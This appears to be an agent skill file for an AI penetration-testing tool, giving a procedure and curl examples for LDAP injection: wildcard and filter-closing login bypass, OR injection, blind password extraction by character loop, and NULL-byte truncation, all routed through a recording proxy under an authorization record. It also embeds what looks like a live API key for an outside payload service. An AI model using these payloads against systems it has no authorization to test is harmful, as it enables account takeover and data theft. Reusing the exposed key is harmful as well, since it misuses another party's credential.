---
name: ldap-injection
description: "Detect and exploit LDAP injection in authentication and search interfaces where user input is embedded in LDAP filters without proper escaping."
---

## When to use

Use after loading the owning family playbook: [injection-ssrf](../../injection-ssrf/SKILL.md).
Apply when the target uses LDAP for authentication, directory lookups, or user/group searches.
Trigger when login forms, user search, or directory browsing endpoints are backed by an LDAP directory.
Relevant for Active Directory, OpenLDAP, and eDirectory environments.
Do not pursue if the application uses parameterised LDAP queries or the backend is purely database-driven.

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- Identified LDAP-backed endpoints: login, user search, directory browse.
- Known username format and directory structure.
- One owned account for testing authentication bypass.
- Baseline responses for valid login, invalid login, and valid search.
- Technology fingerprint suggesting LDAP usage (AD, OpenLDAP).
- Evidence storage with redaction rules.
- A stable candidate ID and dedupe key.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world LDAP injection payloads:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"LDAP Injection","limit":5}'
```

## Procedure

1. **Identify LDAP-backed endpoints.** Check login, user search, and directory listing for LDAP filter patterns.
2. **Test wildcard injection.** Submit `*` as username — if login succeeds or search returns all entries, the filter is injectable.
3. **Test authentication bypass.** Submit `admin)(&)` or `admin)(|(password=*` as the username to close and corrupt the filter.
4. **Test OR injection.** Submit `*)(uid=*))(|(uid=*` to match all users in the directory.
5. **Test attribute extraction.** Use blind injection: `admin)(password=a*` — if response differs from `admin)(password=z*`, the password starts with `a`.
6. **Enumerate users.** Inject `*)(uid=a*` through `*)(uid=z*` to enumerate usernames by first character.
7. **Test NULL byte termination.** Append `%00` to truncate the filter: `admin%00` may bypass additional filter components.
8. **Test special character handling.** Inject `\28`, `\29`, `\2a`, `\5c` (escaped parentheses, asterisk, backslash) to test escaping.
9. **Run negative control.** Submit a properly escaped query and confirm it is handled correctly.
10. **Check error messages.** Look for LDAP error strings in responses that reveal filter structure.
11. **Assess impact.** Determine if authentication bypass, data extraction, or user enumeration is achievable.
12. **Stop at proof.** Do not dump entire directory or escalate beyond the owned account.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Wildcard authentication bypass

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"username":"*","password":"*"}' \
  "https://TARGET/api/login"
```

### Filter closing injection

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"username":"admin)(&)","password":"anything"}' \
  "https://TARGET/api/login"
```

### OR injection to match all users

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"username":"*)(uid=*))(|(uid=*","password":"anything"}' \
  "https://TARGET/api/login"
```

### Blind attribute extraction

```bash
for c in $(echo {a..z} {0..9}); do
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -w "\nCHAR:$c HTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
    -X POST -H "Content-Type: application/json" \
    -d "{\"username\":\"admin)(password=${c}*\",\"password\":\"anything\"}" \
    "https://TARGET/api/login"
done
```

### NULL byte truncation

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"username":"admin%00","password":"anything"}' \
  "https://TARGET/api/login"
```

## Evidence requirements

- Injection point and the LDAP filter structure if discoverable.
- Response diffs between injected and baseline requests.
- Authentication bypass proof or data extraction results.
- Negative control with escaped input.
- Error messages revealing LDAP filter details.

## Outputs and hand-off

Produce a class-specific note with the injection point, filter structure, bypass method, and impact.

Return to the owning [injection and SSRF family](../../injection-ssrf/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md).

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PayloadsAllTheThings LDAP Injection: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection
